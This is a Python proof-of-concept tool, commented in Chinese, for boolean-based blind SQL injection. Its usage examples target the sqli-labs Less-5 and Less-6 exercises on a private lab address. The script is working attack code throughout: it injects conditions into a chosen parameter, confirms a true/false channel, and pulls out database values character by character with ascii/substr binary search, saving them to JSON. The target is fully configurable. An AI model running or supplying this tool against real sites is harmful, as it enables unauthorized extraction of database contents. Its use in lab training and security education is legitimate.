#!/usr/bin/env python3
"""布尔盲注 PoC（参数化 + JSON 导出）

用法:
    python3 sqli_blind.py --url "http://192.168.159.129/sqli-labs/Less-5/" \
        --param id --prefix "1' and " --suffix "-- " --true-mark "You are in" \
        -e "database()" -e "user()" -o result.json

    # Less-6 只换闭合符:
    python3 sqli_blind.py --url ".../Less-6/" --param id --prefix '1" and ' --suffix "-- " \
        -e "database()" -o less6.json
"""
import argparse
import json
import sys
import time
from datetime import datetime

import requests


class BlindInjector:
    def __init__(self, args):
        self.args = args
        self.session = requests.Session()
        self.requests_made = 0

    def is_true(self, cond):
        """发送一次布尔请求：响应里含 true_mark 视为真"""
        payload = "{}{}{}".format(self.args.prefix, cond, self.args.suffix)
        data = {self.args.param: payload}
        if self.args.method.upper() == "POST":
            resp = self.session.post(self.args.url, data=data, timeout=self.args.timeout)
        else:
            resp = self.session.get(self.args.url, params=data, timeout=self.args.timeout)
        self.requests_made += 1
        return self.args.true_mark in resp.text

    def health_check(self):
        if not self.is_true("1=1"):
            return False, "1=1 没有命中，检查 --true-mark / --prefix / --suffix 或目标是否可达"
        if self.is_true("1=2"):
            return False, "1=2 也命中了，--true-mark 不能区分真假，换一个标记"
        return True, ""

    def length(self, expr):
        for n in range(1, self.args.max_len + 1):
            if self.is_true("length(({}))={}".format(expr, n)):
                return n
        return 0

    def char_at(self, expr, pos):
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo + hi) // 2
            if self.is_true("ascii(substr(({}),{},1))>{}".format(expr, pos, mid)):
                lo = mid + 1
            else:
                hi = mid
        return chr(lo)

    def dump(self, expr):
        n = self.length(expr)
        if n == 0:
            print("[-] {}: 长度 0，可能表达式写错或该处无数据".format(expr))
            return ""
        out = ""
        for i in range(1, n + 1):
            out += self.char_at(expr, i)
            print("\r[+] {}: {}".format(expr, out), end="", flush=True)
        print()
        return out


def main():
    ap = argparse.ArgumentParser(description="布尔盲注 PoC（二分法 + JSON 导出）")
    ap.add_argument("--url", required=True, help="注入点 URL")
    ap.add_argument("--param", default="id", help="参数名，默认 id")
    ap.add_argument("--method", default="GET", choices=["GET", "POST", "get", "post"], help="请求方法")
    ap.add_argument("--prefix", default="1' and ", help="闭合前缀，默认 1' and ")
    ap.add_argument("--suffix", default="-- ", help="注释后缀，默认 -- ")
    ap.add_argument("--true-mark", default="You are in", help="命中真条件的页面特征字符串")
    ap.add_argument("-e", "--expr", action="append", required=True, help="要提取的 SQL 表达式，可多次指定")
    ap.add_argument("-o", "--output", help="结果导出为 JSON 文件")
    ap.add_argument("--max-len", type=int, default=64, help="单条结果的最大长度，默认 64")
    ap.add_argument("--timeout", type=float, default=10, help="单个请求超时秒数")
    args = ap.parse_args()

    inj = BlindInjector(args)
    ok, msg = inj.health_check()
    if not ok:
        print("[-] 健康检查失败: {}".format(msg))
        sys.exit(2)
    print("[*] 健康检查通过：布尔信道成立（1=1 真 / 1=2 假）")

    started = datetime.now()
    t0 = time.time()
    results = []
    for expr in args.expr:
        value = inj.dump(expr)
        results.append({"expr": expr, "length": len(value), "value": value})

    elapsed = round(time.time() - t0, 2)
    print("\n[*] 完成: {} 条表达式, {} 次请求, 用时 {:.2f}s".format(
        len(results), inj.requests_made, elapsed))

    if args.output:
        record = {
            "target": {
                "url": args.url, "method": args.method.upper(), "param": args.param,
                "prefix": args.prefix, "suffix": args.suffix, "true_mark": args.true_mark,
            },
            "started_at": started.isoformat(timespec="seconds"),
            "elapsed_sec": elapsed,
            "requests": inj.requests_made,
            "results": results,
        }
        with open(args.output, "w", encoding="utf-8") as fp:
            json.dump(record, fp, indent=2, ensure_ascii=False)
        print("[*] JSON 已导出: {}".format(args.output))


if __name__ == "__main__":
    main()
